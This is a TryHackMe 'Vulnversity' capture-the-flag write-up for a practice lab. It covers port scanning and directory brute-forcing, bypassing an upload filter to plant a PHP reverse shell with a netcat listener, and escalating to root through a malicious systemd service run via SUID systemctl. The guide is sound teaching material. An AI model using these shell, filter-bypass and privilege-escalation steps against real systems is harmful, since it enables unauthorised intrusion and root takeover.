# Vulnversity

**Platform:** TryHackMe · **Difficulty:** Easy
**Skills:** active recon, web app attack (file upload), privilege escalation

A beginner box that walks through the full methodology chain:
**Scan → Enumerate → Exploit → Privilege Escalation.**

---

## 1. Scanning (nmap)

Scanned the target for open ports, their services and versions. This maps the
attack surface – you can't attack what you can't see, so this is always the first
step.

## 2. Enumeration (gobuster)

gobuster brute-forces hidden directories, files and subdomains using a wordlist.
Used here to find the upload directory that later allowed uploading a shell.

Nmap said *where* (open web port); gobuster found the actual *entry point*.

## 3. Exploitation (file upload bypass + reverse shell)

The upload form **blocked `.php`** files (a blacklist filter). Using **Burp Suite
(Intruder)** I fuzzed which extensions were accepted and found that `.phtml` got
through – the server still executes `.phtml` as PHP.

Downloaded a PHP reverse shell, set the **IP to my VPN (tun0) address** and a
**port**, so the shell knows where to call back. Then renamed it to bypass the
filter:

```bash
mv php-reverse-shell.php php-reverse-shell.phtml
```

- `mv` renames the file. `.php` is blocked, `.phtml` is allowed but still runs as
  PHP → blacklist bypass while keeping code execution.

A **reverse shell** connects back from the target to my machine. I listened for
that callback with netcat:

```bash
nc -lvnp <port>
```

Uploading and triggering the `.phtml` gave an initial shell as a low-privilege
user.

## 4. Privilege Escalation (SUID systemctl)

### Find SUID binaries

```bash
find / -user root -perm -4000 -exec ls -ldb {} \;
```

- `find /` – search the whole filesystem from root
- `-user root` – files owned by root
- `-perm -4000` – files with the **SUID bit** set (4000 = SUID)
- `-exec ls -ldb {} \;` – run `ls -ldb` on each hit (`{}` = the file, `\;` ends -exec)

Lots of `permission denied` lines are **normal** – a low-priv user can't read every
directory. Hide them by sending errors to nowhere:

```bash
find / -user root -perm -4000 2>/dev/null
```

Look for an **unusual** SUID binary. Normal/harmless ones: `passwd`, `sudo`, `su`,
`ping`, `mount`. Here **`systemctl`** stood out – it should not be SUID.

### What SUID means

Normally a program runs with the privileges of the **user who starts it**. With
the **SUID bit** set, it runs with the privileges of the file's **owner**. Owned by
root + SUID → it runs **as root** no matter who starts it.

- `passwd` is SUID-root but safe: it can *only* change passwords.
- `systemctl` is SUID-root and dangerous: it is flexible enough to run **any**
  command as root (via a service's `ExecStart`).

So SUID-root is only a problem when the binary is powerful enough to be abused.
**GTFOBins** is the reference site listing how to abuse SUID/sudo binaries.

### Check the target

```bash
ls -l /bin/systemctl
```

An `s` in the owner's permissions (e.g. `-rwsr-xr-x`) confirms SUID.

### Abuse systemctl (from GTFOBins)

`systemctl` runs as root → it can start services → a service runs whatever is in
`ExecStart` → so `ExecStart` runs **as root**.

1. Write a malicious service file. `ExecStart` copies the root-only file to a
   readable location:

```bash
echo '[Service]
Type=oneshot
ExecStart=/bin/sh -c "cat /root/root.txt > /tmp/root-flag"
[Install]
WantedBy=multi-user.target' > /tmp/root.service
```

- `Type=oneshot` – runs once and exits
- `ExecStart=` – the command that runs when the service starts (the payload)
- `WantedBy=multi-user.target` – required in `[Install]` so `enable` works

2. Register the service with systemd:

```bash
/bin/systemctl link /tmp/root.service
```

3. Enable and immediately start it (`--now`). Because systemctl runs as root, the
   `ExecStart` command runs as root:

```bash
/bin/systemctl enable --now /tmp/root.service
```

4. Read the output (now in a readable location):

```bash
cat /tmp/root-flag
```

**In short:** systemctl-as-root was the *lever*, the service file was the
*wrapper*, and `ExecStart` was the *command executed with root power*.

---

## Key takeaways
- The methodology chain: **scan → enumerate → exploit → privesc**.
- File upload **blacklist bypass** (`.php` → `.phtml`).
- **Reverse shell** + netcat listener + your own VPN (tun0) IP.
- **SUID**: a program runs with the owner's rights, not the starter's.
- Dangerous SUID binaries are the *flexible* ones that can run arbitrary commands.
- **GTFOBins** is the go-to reference for abusing SUID/sudo binaries.
- `find / -perm -4000 2>/dev/null` to hunt SUID files.
